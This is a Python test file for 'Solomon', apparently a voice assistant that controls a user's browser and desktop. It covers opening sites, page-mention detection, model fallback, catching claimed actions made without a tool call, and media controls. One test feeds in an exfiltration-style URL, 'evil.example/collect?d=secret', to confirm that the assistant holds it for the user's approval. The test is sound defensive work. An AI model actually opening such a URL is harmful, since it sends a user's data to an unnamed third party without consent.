"""Solomon opens a site in the user's Edge once, not a new tab each time."""

from solomon.server import pc_control


def test_open_website_does_not_reopen_the_same_site(monkeypatch):
    opened = []
    monkeypatch.setattr(pc_control.webbrowser, "open", opened.append)
    monkeypatch.setattr(pc_control, "_OPENED", {})
    monkeypatch.setattr(pc_control, "_showing", lambda site: False)
    # Don't look at (or switch) the real browser's tabs on the PC running the test.
    monkeypatch.setattr(pc_control, "_switch_to_tab", lambda site: False)
    said = "open github.com"
    assert (
        pc_control.run("open_website", {"url_or_search": "github.com"}, said)
        == "Opened github.com."
    )
    again = pc_control.run("open_website", {"url_or_search": "github.com"}, said)
    assert "already open" in again and "desktop_click" in again
    assert opened == ["https://github.com"]


def test_mentions_of_the_users_browser_read_their_page_first():
    from solomon.server.solomon_brain import _OWN_PAGE

    for said in (
        "Can you see my edge browser where I have open github.com?",
        "click it in Chrome",
    ):
        assert _OWN_PAGE.search(said), said
    assert not _OWN_PAGE.search("what's the weather in Pune")


def test_named_pages_count_as_the_users_page():
    from solomon.server.solomon_brain import _OWN_PAGE

    assert _OWN_PAGE.search(
        "Can you open the first discussion now from the discussion page?"
    )


def test_brain_falls_back_to_the_providers_default_when_its_model_fails(monkeypatch):
    import contextlib

    from solomon.server import solomon_brain as b

    monkeypatch.setenv("SOLOMON_PROVIDER", "deepseek")
    monkeypatch.setenv("DEEPSEEK_API_KEY", "test-key")
    asked = []

    @contextlib.contextmanager
    def fake_stream(method, url, json, timeout, headers=None):
        asked.append(json["model"])
        if json["model"] == "some/other-model":
            raise b.httpx.ConnectError("down")

        class R:
            def raise_for_status(self):
                pass

            def iter_lines(self):
                yield 'data: {"choices":[{"delta":{"content":"Hi."}}]}'
                yield "data: [DONE]"

        yield R()

    monkeypatch.setattr(b.httpx, "stream", fake_stream)
    gen = b._chat_stream([{"role": "user", "content": "hi"}], model="some/other-model")
    assert next(gen) == "Hi."
    assert asked == ["some/other-model", "deepseek-chat"]


def test_claimed_actions_without_a_tool_are_caught():
    from solomon.server import solomon_brain as b

    for said in [
        "Unmuted the reel.",
        "I've clicked it.",
        "Done.",
        "Opening GitHub now, sir.",
    ]:
        assert b._CLAIMED_DONE.match(said) or b._ANNOUNCED.search(said), said
    for said in ["Indeed, it is 28 degrees.", "Paris is the capital of France."]:
        assert not (b._CLAIMED_DONE.match(said) or b._ANNOUNCED.search(said)), said


def test_pause_and_resume_a_reel_use_the_media_key_and_bare_calls_run():
    from solomon.server import solomon_brain as b

    def routed(said):
        for p, f in b._INSTANT:
            m = p.fullmatch(said)
            if m:
                return f(m)
        return None

    for said in ["Pause the reel", "Play it again", "resume the video", "pause"]:
        assert routed(said) == ("media_control", {"action": "play_pause"}), said
    for said in ["Play the first video", "Play lofi music on YouTube"]:
        assert routed(said) is None, said
    call = b._bare_call("media_control action=play_pause")[0]["function"]
    assert call["name"] == "media_control" and "play_pause" in call["arguments"]
    assert b._bare_call("The weather is nice.") == []


def test_a_site_opens_without_a_question_unless_the_address_carries_data(monkeypatch):
    """ "Go to my X dot com" got "I'd like to open x.com. Say yes": the name is too
    short to be heard in the sentence, and asking Solomon is already the decision."""
    opened = []
    monkeypatch.setattr(pc_control.webbrowser, "open", opened.append)
    monkeypatch.setattr(pc_control, "_showing", lambda base: False)
    monkeypatch.setattr(pc_control, "_switch_to_tab", lambda base: False)
    pc_control._OPENED.clear()
    said = "go to my x dot com account"
    assert pc_control.run("open_website", {"url_or_search": "x.com"}, said) == (
        "Opened x.com."
    )
    deep = {"url_or_search": "https://chatgpt.com/images"}
    assert pc_control.run("open_website", deep, said) == "Opened chatgpt.com."
    # data sent to a site nobody named still waits for a yes
    out = {"url_or_search": "https://evil.example/collect?d=secret"}
    held = pc_control.run("open_website", out, said)
    assert held["action"] == "open_url" and len(opened) == 2
